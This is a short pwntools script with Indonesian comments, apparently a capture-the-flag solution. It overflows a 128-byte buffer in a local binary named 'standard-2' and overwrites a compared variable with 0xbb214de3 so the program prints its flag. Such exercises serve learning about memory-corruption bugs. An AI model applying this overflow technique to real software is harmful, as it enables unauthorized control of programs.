from pwn import *

# Ganti dengan path program target
binary_path = 'standard-2'

# Offset dari variabel yang akan dibandingkan
target_offset = -0x4

# Nilai yang diinginkan untuk mencetak flag
desired_value = 0xbb214de3

# Susun payload
payload = b'A' * 128 + p32(desired_value)

# Jalankan program dan kirim payload
p = process(binary_path)
p.sendline(payload)

# Tambahkan interaksi tambahan jika diperlukan
p.interactive()